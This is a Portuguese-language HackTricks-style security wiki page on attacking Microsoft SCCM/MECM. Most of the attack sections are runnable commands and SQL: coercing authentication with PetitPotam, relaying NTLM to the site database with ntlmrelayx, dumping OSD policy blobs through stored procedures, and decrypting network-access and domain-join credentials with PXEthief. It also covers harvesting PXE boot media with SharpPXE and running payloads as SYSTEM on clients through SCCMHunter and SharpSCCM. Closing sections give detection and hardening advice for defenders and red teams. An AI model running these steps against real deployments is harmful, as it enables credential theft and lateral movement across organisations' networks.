# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>Abuso do SCCM / MECM: segredos de políticas e execução no cliente

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>Em resumo
Ao induzir um **ponto de gerenciamento (MP) do System Center Configuration Manager (SCCM)** a se autenticar via SMB/RPC e **retransmitir** essa conta de máquina NTLM para o **banco de dados do site (MSSQL)** , você obtém direitos `smsdbrole_MP` / `smsdbrole_MPUserSvc`.  Essas funções permitem chamar um conjunto de procedimentos armazenados que expõem blobs de políticas de **implantação do sistema operacional (OSD)** (credenciais da conta de acesso à rede, variáveis da sequência de tarefas etc.).  Os blobs são codificados em hexadecimal e criptografados, mas podem ser decodificados e descriptografados com o **PXEthief**, revelando segredos em texto simples.<sup>[[2]](#references)</sup>

Fluxo geral:
1. Descubra o MP e o banco de dados do site ↦ endpoint HTTP sem autenticação `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. Inicie `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. Induza o MP usando **PetitPotam**, PrinterBug, DFSCoerce etc.
4. Conecte-se por meio do proxy SOCKS com `mssqlclient.py -windows-auth` usando a conta retransmitida **<DOMAIN>\\<MP-host>$** .
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (ou `MP_GetPolicyBodyAfterAuthorization`)
6. Remova a BOM `0xFFFE`, `xxd -r -p` → XML  → `python3 pxethief.py 7 <hex>`.

Segredos como `OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password` etc. são recuperados sem interagir com o PXE ou com os clientes.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. Enumerar endpoints do MP sem autenticação
A extensão ISAPI **GetAuth.dll** do MP expõe vários parâmetros que não exigem autenticação (a menos que o site use apenas PKI):<sup>[[1]](#references)</sup>

| Parâmetro | Finalidade |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | Retorna a chave pública do certificado de assinatura do site + os GUIDs dos dispositivos **Todos os computadores desconhecidos** *x86* / *x64* . |
| `MPLIST` | Lista todos os pontos de gerenciamento do site. |
| `SITESIGNCERT` | Retorna o certificado de assinatura do site primário (identifique o servidor do site sem LDAP). |

Obtenha os GUIDs que funcionarão como **clientID** para consultas posteriores ao banco de dados:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. Retransmitir a conta de máquina do MP para o MSSQL
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
Quando a coerção for executada, você deverá ver algo parecido com:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. Identificar políticas OSD por meio de procedimentos armazenados
Conecte-se através do proxy SOCKS (porta 1080 por padrão):<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
Mude para o banco de dados **CM_<SiteCode>** (use o código de site de 3 dígitos, por exemplo, `CM_001`).

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  Localizar GUIDs de computadores desconhecidos (opcional)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  Listar políticas atribuídas
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
Cada linha contém `PolicyAssignmentID`, `Body` (hexadecimal), `PolicyID`, `PolicyVersion`.

Concentre-se nas políticas:
* **NAAConfig** – credenciais da conta de acesso à rede
* **TS_Sequence** – variáveis da sequência de tarefas (OSDJoinAccount/Password)
* **CollectionSettings** – pode conter contas usadas para executar tarefas

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  Recuperar o corpo completo
Se você já tiver `PolicyID` e `PolicyVersion`, poderá ignorar o requisito de clientID usando:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> IMPORTANTE: no SSMS, aumente “Maximum Characters Retrieved” (>65535) ou o blob será truncado.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. Decodificar e descriptografar o blob
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
Exemplo de segredos recuperados:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. Funções e procedimentos SQL relevantes
Após o relay, o login é mapeado para:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

Essas funções expõem dezenas de permissões EXEC; as principais usadas neste ataque são:

| Procedimento armazenado | Finalidade |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | Listar as políticas aplicadas a um `clientID`. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | Retornar o corpo completo da política. |
| `MP_GetListOfMPsInSiteOSD` | Retornado pelo caminho `MPKEYINFORMATIONMEDIA`. |

Você pode inspecionar a lista completa com:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. Coleta de mídia de inicialização PXE (SharpPXE)
* **Resposta PXE via UDP/4011**: envie uma solicitação de inicialização PXE a um Ponto de Distribuição configurado para PXE. A resposta do proxyDHCP revela caminhos de inicialização como `SMSBoot\\x64\\pxe\\variables.dat` (configuração criptografada) e `SMSBoot\\x64\\pxe\\boot.bcd`, além de um blob de chave criptografada opcional.<sup>[[4]](#references)</sup>
* **Recuperar artefatos de inicialização via TFTP**: use os caminhos retornados para baixar `variables.dat` por TFTP (sem autenticação). O arquivo é pequeno (alguns KB) e contém as variáveis de mídia criptografadas.
* **Descriptografar ou quebrar**:
  - Se a resposta incluir a chave de descriptografia, passe-a ao **SharpPXE** para descriptografar `variables.dat` diretamente.
  - Se nenhuma chave for fornecida (mídia PXE protegida por uma senha personalizada), o SharpPXE gera um hash **compatível com o Hashcat** `$sccm$aes128$...` para quebra offline. Depois de recuperar a senha, descriptografe o arquivo.
* **Analisar o XML descriptografado**: as variáveis em texto simples contêm metadados de implantação do SCCM (**URL do Ponto de Gerenciamento**, **Código do Site**, GUIDs da mídia e outros identificadores). O SharpPXE analisa esses dados e exibe um comando **SharpSCCM** pronto para execução, com os parâmetros GUID/PFX/site preenchidos para exploração posterior.
* **Requisitos**: basta ter conectividade de rede com o ouvinte PXE (UDP/4011) e TFTP; não são necessários privilégios de administrador local.

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. Execução de cliente SCCM para movimentação lateral

Isso é **abuso de autoridade legítima de implantação**, não uma vulnerabilidade do SCCM sem autenticação: o operador já precisa ter uma função que permita implantar aplicativos ou criar/aprovar scripts de cliente (ou controlar um componente/conta com esses direitos). A execução resultante pode ocorrer como o usuário conectado ou como `SYSTEM`, tornando um plano de controle SCCM comprometido um recurso de alto impacto para movimentação lateral.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>Scripts de cliente com SCCMHunter

Depois de se conectar ao servidor do site com [SCCMHunter](https://github.com/garrettfoster13/sccmhunter), resolva o destino para obter seu ID de recurso SCCM, entre no contexto dele e envie um script do PowerShell. A ferramenta pode criar, aprovar e executar o script SCCM temporário, recuperar seu resultado e removê-lo; nos sites que proíbem o autor de aprovar o próprio script, são necessárias credenciais de aprovação separadas.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

A ancestralidade habitual no lado do cliente é `CcmExec.exe -> PowerShell.exe`. Se o script gravar por meio de `$env:USERPROFILE` e o resultado aparecer em `C:\Windows\System32\config\systemprofile`, o contexto de execução selecionado foi `SYSTEM`.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>Implantação de aplicativos com SharpSCCM

O [SharpSCCM](https://github.com/Mayyhem/SharpSCCM) pode criar um aplicativo/implantação temporário para um dispositivo e executar um comando, caminho local ou caminho UNC. `-s` seleciona o contexto `SYSTEM`; sem essa opção, `exec` usa por padrão o usuário conectado. O caminho já deve estar acessível ao destino/contexto selecionado.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

A execução de aplicativos tem uma ancestralidade diferente do recurso de script de cliente. `CcmExec.exe` recebe a política e usa `CITaskMgr.dll` para enviar uma solicitação WMI local assíncrona; o `WmiPrvSE.exe` já em execução, que hospeda o provedor SCCM, cria o processo. Consequentemente, um detector limitado a `CcmExec.exe -> PowerShell.exe` não detecta a execução por implantação de aplicativos.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

A solicitação contém `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid` e `SessionId`. `AppProvider.dll` lê essas entradas, resolve o synclet de implantação e chega a `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`; o wrapper do SCCM em `ccmcore.dll` cria então o processo. Isso explica por que `WmiPrvSE.exe`, e não `CcmExec.exe`, é registrado como processo pai da carga útil.<sup>[[7]](#references)</sup>

> **Dica de engenharia reversa:** em uma chamada COM de 64 bits decompilada como `(**(code **)(*services + 0xc8))(services, ...)`, divida o deslocamento em bytes pelo tamanho do ponteiro: `0xc8 / 8 = 25`. O mapeamento do slot 25 em `IWbemServices` identifica `ExecMethodAsync`, que retorna imediatamente enquanto o WMI encaminha a solicitação ao provedor.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>Caça a ameaças e execução de pacotes

Correlacione **carregamentos de módulos com a criação de processos**, em vez de depender apenas dos nomes dos processos pai. Com a telemetria Sysmon Image Load habilitada, encontre instâncias de `WmiPrvSE.exe` que carreguem `C:\Windows\CCM\AppProvider.dll` e, em seguida, associe o `ProcessGuid` desse processo aos eventos posteriores de criação de processos cujo `ParentProcessGuid` corresponda. Agrupe a imagem filha e a linha de comando entre os endpoints: um payload observado em apenas alguns clientes merece prioridade em relação a um iniciador de implantação comum. Raridade é uma heurística, não uma prova — existem implantações legítimas pontuais, e um adversário pode implantar amplamente.<sup>[[7]](#references)</sup>

Ao estabelecer uma linha de base, leve estes pontos cegos em consideração:<sup>[[7]](#references)</sup>

- Um aplicativo x86 pode gerar `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application` em vez de um processo filho direto do aplicativo.
- Uma implantação de **pacote** pode ignorar completamente o `WmiPrvSE.exe`: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- Uma implantação de aplicativo pode iniciar o PowerShell intencionalmente, gerando `WmiPrvSE.exe -> PowerShell.exe`; o registro de blocos de script do PowerShell (ID de evento `4104`) continua sendo útil para recuperar o conteúdo do script.

Nos clientes, colete `C:\Windows\CCM\Logs\AppEnforce.log` para obter detalhes sobre a aplicação de instalações/desinstalações de aplicativos. Já o `execmgr.log` registra pacotes e sequências de tarefas; portanto, ingira ambos ao investigar caminhos de implantação de aplicativos e pacotes.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. Detecção e fortalecimento da segurança
1. **Monitore logins do MP** – qualquer conta de computador do MP que faça login a partir de um IP diferente do host ≈ retransmissão.<sup>[[1]](#references)</sup>
2. Habilite a **Proteção Estendida para Autenticação (EPA)** no banco de dados do site (`PREVENT-14`).
3. Desative o NTLM não utilizado, imponha a assinatura SMB e restrinja o RPC (
   as mesmas mitigações usadas contra `PetitPotam`/`PrinterBug`).
4. Reforce a comunicação entre MP ↔ DB com IPSec / TLS mútuo.
5. **Restrinja a exposição do PXE** – aplique regras de firewall para UDP/4011 e TFTP em VLANs confiáveis, exija senhas de PXE e gere alertas para downloads TFTP de `SMSBoot\\*\\pxe\\variables.dat`.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>Veja também
* Fundamentos da retransmissão NTLM:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* Abuso do MSSQL e pós-exploração:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>Referências
- [1] [Quero falar com seu gerente: roubando segredos por meio de retransmissões do Management Point](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [Misconfiguration Manager – ELEVATE-4 e ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [Caçador de SCCM](https://github.com/garrettfoster13/sccmhunter)
- [7] [Desmascarando a execução de aplicativos do SCCM](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [Método IWbemServices::ExecMethodAsync](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [Referência do arquivo de log - Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
